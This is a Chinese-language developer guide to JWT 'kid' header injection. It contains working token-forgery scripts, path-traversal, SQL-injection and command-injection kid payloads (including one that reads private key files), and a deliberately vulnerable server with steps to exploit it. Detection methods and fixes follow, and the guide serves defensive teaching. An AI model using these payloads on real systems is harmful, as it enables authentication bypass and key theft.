```yaml
---
title: JWT "kid" 标头参数注入
description: 面向开发者的 JWT kid 标头参数注入漏洞指南——攻击者如何利用可控的密钥 ID 实现路径遍历、SQL 注入、命令注入和算法混淆以伪造有效令牌，以及检测与缓解方法。
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# JWT "kid" 标头参数注入

JSON Web Token（JWT）是一种 base64url 编码的签名容器，由三部分组成：**标头**（header）、**载荷**（payload）和**签名**（signature）。标头携带关于令牌的元数据——最重要的是签名算法（`alg`），以及可选的**密钥 ID**（`kid`）。`kid` 参数的用途是告诉验证方应使用一组密钥中的*哪一把*来校验签名。

`kid` 字段之所以能够生效，是因为服务器**将其视为查找提示并予以信任**。当应用程序将攻击者可控的 `kid` 直接拼入文件系统路径、SQL 查询或 shell 命令以获取验证密钥时，攻击者就能诱使服务器使用攻击者选定的密钥材料——从而伪造出能够通过验证的令牌。

本页将解释该漏洞，逐步分析真实的利用代码，并给出具体的修复方案。

---

## 速览

| 属性 | 详情 |
|---|---|
| **根本原因** | 未经验证的 `kid` 标头值被用于解析或获取验证密钥 |
| **影响** | 完全身份验证绕过、权限提升、密钥泄露、远程代码执行（通过命令注入） |
| **主要 CWE** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) 加密签名验证不当、[CWE-73](https://cwe.mitre.org/data/definitions/73.html) 路径遍历、[CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQL 注入、[CWE-78](https://cwe.mitre.org/data/definitions/78.html) 操作系统命令注入 |
| **严重性** | 高危至严重 |
| **漏洞所在位置** | 负责解析密钥的应用程序胶水代码——JWT 库本身通常不会替你解析 `kid` |
| **首次广泛记载** | 大约在 2015–2016 年，与 `alg` 混淆研究一同出现（例如 Tim McLean 的“Critical vulnerabilities in JSON Web Token libraries”） |

---

## `kid` 是什么以及为何危险

在 [RFC 7515（§4.1.4）](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4) 中，`kid` 是一个“提示”，用于标识保护 JWS 所使用的密钥。一个典型的标头如下所示：

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

令牌以三个由点分隔的 base64url 段传输：

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

以下两个事实使攻击者对此产生兴趣：

1. **标头没有被任何人签名。** 标头在签名验证*之前*就被读取，因此攻击者可以将 `kid` 设置为任意字符串——路径分隔符、空格、单引号、shell 元字符。Base64url 编码对解码后的 JSON 内容没有任何限制。
2. **服务器在知道令牌是否合法之前就处理了 `kid`。** 密钥查找先发生；验证在其后进行。

该漏洞不在 JWT 库中。像 `jsonwebtoken`（Node.js）、`PyJWT` 和 `jjwt` 这样的库期望*你*提供正确的密钥。漏洞出现在将 `kid` 映射到密钥的代码中。

---

## 为什么它很重要

- **完全的身份验证绕过。** 攻击者出示一个自签名的令牌，服务器将其接受为 `admin`、`root` 或任何其他身份的有效会话。
- **无需用户交互。** 一旦攻击者知道（或能猜到）密钥的解析方式，整个攻击就可以离线进行。
- **密钥材料泄露。** 路径遍历和命令注入可以从服务器读取私钥（`/etc/ssl/private/...`、应用程序机密）。
- **与 `alg` 混淆链式利用。** 即使是使用非对称 RSA 密钥的服务器，也可能被降级为对称 HMAC，并使用*公钥*作为 HMAC 机密。
- **日志中无迹可寻。** 验证失败和成功看起来与正常流量无异；除非你额外添加，否则没有第二重因素或异常检测。

---

## 攻击剖析

攻击总是遵循相同的形式：

```
 Attacker
   │
   │ 1. Forge JWT: set a malicious kid and an HS256 (or downgraded) alg,
   │    then sign with the key material the server will derive.
   ▼
┌───────────────────────────────┐
│ Header                        │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Server resolves verification key using kid
   ▼
┌───────────────────────────────┐
│ Key resolution                │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → reads /dev/null (empty)   │
└───────────────────────────────┘
   │
   │ 3. Signature checked with derived key
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token accepted → authenticated as admin
   ▼
 Authentication bypass
```

具体来说，攻击者执行以下步骤：

1. 从目标获取*任意*一个令牌（或者直接解码公开的 JWT 格式——标头格式是有文档记载的）。
2. 构造一个新的标头，其中包含恶意的 `kid`，并且通常设置 `"alg": "HS256"`。
3. 使用服务器将派生出的机密对令牌进行签名：
   - 当 `kid` 指向 `/dev/null` 时，使用空字符串；
   - 当利用 `alg` 混淆时，使用公钥文件的字节；
   - 当 `kid` 向 SQL 注入 `UNION SELECT` 时，使用攻击者选定的字符串；
   - 当服务器执行 `kid` 时，使用 shell 命令的输出。
4. 发送令牌。服务器使用恶意的 `kid` 解析密钥，基于该派生密钥验证签名，并接受令牌。

---

## 攻击变体

### 1. 路径遍历 → 空密钥伪造（`/dev/null`）

最著名的变体。服务器根据 `kid` 构建文件系统路径：

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

攻击者发送：

```
kid = "../../../../../../dev/null"
```

服务器解析 `/opt/app/keys/../../../../../../dev/null` → `/dev/null`，读取一个**空文件**，并使用**空的 HMAC 机密**来验证签名。使用空密钥进行签名非常容易：

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

注意：

- 当基路径是绝对路径时，`path.join()` / `path.resolve()` **并不能**拯救你。规范化会将 `..` 段一直折叠到文件系统根目录，因此 `path.join('/opt/app/keys', '../../../../dev/null')` 仍然会到达 `/dev/null`。只有显式的包含关系检查才能修复此问题。
- 任何*已知*的文件内容都可以用同样的方式利用，而不仅仅是空文件。如果攻击者能够预测或获取文件字节，这些字节就会成为 HMAC 机密。PEM 文件是常见的目标，因为它们是公开的。

### 2. SQL 注入 → 攻击者选定密钥

有些应用程序将密钥材料存储在数据库中，并按 `kid` 进行查找：

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

攻击者发送：

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

服务器执行：

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

查询将攻击者的字面量作为密钥材料返回，攻击者随即使用它进行签名：

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

注意：

- 具体的引号和注释语法因数据库而异（`-- ` 适用于 SQLite、PostgreSQL、MySQL；`/*` 也适用于 MySQL）。请针对目标的数据库方言进行测试。
- 修复方法与任何 SQL 注入相同：使用参数化查询，绝不要进行字符串拼接。

### 3. 命令注入 → RCE / 任意文件读取

如果服务器调用 shell 来获取密钥文件：

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

攻击者可以突破路径限制并执行任意命令：

```
kid = "; whoami #"
```

服务器执行：

```sh
cat /opt/app/keys/; whoami #
```

`cat` 在虚假路径上失败，`whoami` 打印输出，攻击者由此获得一个命令执行原语。更进一步，攻击者可以读取服务器的私钥材料：

```
kid = "; cat /etc/ssl/private/keys.db #"
```

注意：

- 此处的命令注入通常被用于演示**远程代码执行**或**文件泄露**；它是比单纯伪造签名更强力的原语。
- Shell 元字符在 base64url 编码后得以保留，因此 `;`、`$`、`` ` ``、`&`、`|` 和 `#` 会原封不动地出现在解码后的标头中。

### 4. 算法混淆（`kid` + `alg`）

`kid` 攻击通常与经典的**算法混淆**弱点配合使用：服务器通常使用 RSA 公钥进行验证，但验证调用错误地允许了 `HS256`。攻击者将 `kid` 设置为*公钥*文件的名称，并使用公钥的*字节*作为 HMAC 机密进行签名。

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

攻击：

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

服务器加载 `public.pem`，将其 PEM 字节解释为 HMAC 机密，并且——因为 `HS256` 在允许的算法列表中——验证了攻击者的令牌。这一类精确的缺陷于 2015 年由 Tim McLean 记录，并在多个流行的 JWT 库中被发现。

---

## 一个完整的易受攻击服务器（路径遍历）

要在本地复现该攻击，这是一个最小化的有缺陷验证器：

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

利用方法：

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

如果 `keys/` 目录与服务器位于同一目录下，路径 `keys/../../../../../../dev/null` 会爬出项目目录并落在 `/dev/null` 上。服务器读取到零字节，空字符串 HMAC 签名即可匹配。

---

## 检测与测试

### 手动测试

1. 解码令牌并检查标头：服务器是否会回显或接受任意的 `kid`？
2. 使用以下每种 `kid` 值发送令牌并观察行为：
   - `../../../../../../etc/passwd` — 路径遍历（观察时序、错误或验证结果的变化），
   - `' UNION SELECT 'pwned' -- ` — SQL 注入（使用 `pwned` 作为密钥签名），
   - `; sleep 5 #` — 命令注入（观察是否存在 5 秒延迟），
   - 已知的公钥文件名与 `alg: HS256` 组合 — 算法混淆。
3. 返回 200 且带有攻击者选定的声明，即确认绕过成功。

### 工具

**jwt_tool** — 生态：Python 3.x / CLI。它可以自动执行标头篡改和重新签名：

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

其他选择：Burp Suite 的 **JWT Editor** 扩展，以及 Web Security Academy 中的 PortSwigger **JWT authentication bypass via `kid` header path traversal** 实验。

### 静态分析

在代码库中搜索流入危险汇点（sink）的 `kid`：

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

任何将 `kid` 拼接到路径、SQL 字符串或 shell 命令中的命中项都是一个发现。请注意，当基路径是绝对路径时，`path.join` 和 `path.resolve` *并非*自动安全。

---

## 修复与缓解措施

### 1. 注册表 / 允许列表（首选）

绝不要根据攻击者输入动态解析密钥。维护一个显式的 `kid` → 密钥对象映射，其中 `kid` 是服务器选定的不透明标识符：

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

该映射就是契约：未知的 `kid` → 拒绝。永远不涉及文件系统、SQL 或 shell。

### 2. 参数化查询（如果数据库不可避免）

如果你确实必须将密钥材料存储在数据库中，至少应使用参数化查询：

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

参数化修复了注入问题，但**没有**修复信任问题：攻击者仍然可以枚举有效的 ID。请将其与注册表模式结合使用——只存储服务器颁发的不透明 ID，并将任何未知 ID 视为错误。

### 3. 输入验证作为纵深防御

在任何查找*之前*验证 `kid`，即使使用允许列表：

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

仅进行格式验证并非完整的修复（格式合法的 UUID 仍然可以指向敏感行），但它能够直接消灭路径遍历和命令注入变体，而且添加成本很低。

### 4. 固定算法

- 在每把密钥旁存储预期的算法，并拒绝不匹配的情况（参见上面的注册表示例）。
- 对于使用非对称密钥的验证器，绝不要将 `HS256` 包含在允许列表中。`algorithms` 数组是一个安全控制，而不是便利功能。
- 拒绝歧义：如果密钥条目声明为 `RS256`，那么对于该 `kid`，声称 `alg: HS256` 的令牌必须验证失败。

### 5. 更安全的密钥分发（JWKS）

如果你需要在不重新部署的情况下进行密钥轮换，请通过 JWKS 端点提供密钥，并使用加固的客户端获取：

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

硬编码 `jwksUri`；绝不要信任 `jku` 标头；使用 TLS；并固定 `algorithms: ['RS256']`（或你预期的非对称算法集）。

### 6. 验证完整的声明集

密钥处理只是 JWT 安全的一半。签名验证后，务必校验 `exp`、`nbf`、`iss` 和 `aud`，并使用库的内置验证，而不是手写检查逻辑。

---

## 权衡

| 方案 | 安全性 | 运维成本 | 备注 |
|---|---|---|---|
| 静态注册表 / 允许列表 | 最佳 | 低 | 密钥轮换时需手动操作；`kid` 集合随应用一同版本化 |
| 数据库后端查找（参数化） | 良好 | 中 | 为身份验证路径增加了数据库依赖；仍需要服务器颁发的不透明 ID |
| 仅格式验证 | 本身较弱 | 低 | 可阻止路径/命令变体；无法阻止 SQLi 或 ID 枚举 |
| JWKS 端点 | 中–良 | 中–高 | 无需重新部署即可轮换；注意 `jku`/SSRF 攻击面、缓存和算法固定 |
| 共享机密 HMAC（HS*） | 对多方场景较差 | 低 | 每个持有该机密的人都能铸造令牌；优先使用非对称算法 |

注册表方案在密钥轮换时需要更改部署配置。对大多数系统而言，务实的折衷方案是：**在配置中存储 `kid` 值的允许列表**，每个值映射到一个密钥引用——这样 `kid` 永远不会接触文件系统路径、SQL 语句或 shell 命令。

---

## 最佳实践清单

- [ ] 将**整个 JWT 标头**视为不可信输入——包括 `kid`、`jku`、`jwk`、`x5u`、`x5c`。
- [ ] 绝不要将 `kid` 拼接到文件系统路径、SQL 字符串、shell 命令或 URL 中。
- [ ] 仅从服务器端注册表中解析密钥，该注册表以服务器颁发的不透明 ID 为键。
- [ ] 拒绝未知的 `kid` 值，而不是回退到默认密钥。
- [ ] 对 `kid` 进行格式验证（例如 UUID 或 `^[A-Za-z0-9-]{1,64}$`），作为纵深防御。
- [ ] 为每把密钥固定算法；绝不允许对非对称密钥使用对称算法。
- [ ] 在签名验证后校验 `exp`、`nbf`、`iss` 和 `aud`。
- [ ] 对任何多方场景使用非对称算法（`RS256`、`ES256`、`EdDSA`）；如果确实需要 HS*，则保持 HMAC 机密的高熵并定期轮换。
- [ ] 添加对重复验证失败和意外 `kid` 值的监控。

---

## 相关的标头参数攻击

`kid` 并不是唯一可以被武器化的标头参数：

| 标头 | 攻击 | 备注 |
|---|---|---|
| `kid` | 路径遍历、SQLi、命令注入、算法混淆 | 本页已涵盖 |
| `jku` | SSRF / 获取攻击者托管的 JWKS | 对照允许列表验证 URL；绝不要获取任意 URL |
| `jwk` | 嵌入式攻击者密钥 | 拒绝令牌内嵌的密钥，除非应用程序确实需要 |
| `x5u` / `x5c` | 攻击者提供的 X.509 证书链 / SSRF | 固定 CA，并对照可信根验证证书链 |
| `alg` | 算法混淆 / `none` | 始终传递显式的 `algorithms` 允许列表 |

---

## 参考资料

- RFC 7515 — JSON Web Signature (JWS): [`kid` definition](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) — 包含 `kid` 路径遍历实验
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) — JWT 测试工具包

---

## 总结

JWT `kid` 标头参数注入是一种高危身份验证缺陷，根源在于代码将攻击者可控的标头字段视为可信的密钥选择原语。无论它被喂给什么——文件系统路径、SQL WHERE 子句、shell 命令还是算法决策——都会成为伪造原语。修复方法说起来简单，实现成本也很低：**彻底让 `kid` 远离路径、语句和命令，并且仅从固定了算法的服务器端注册表中解析密钥。**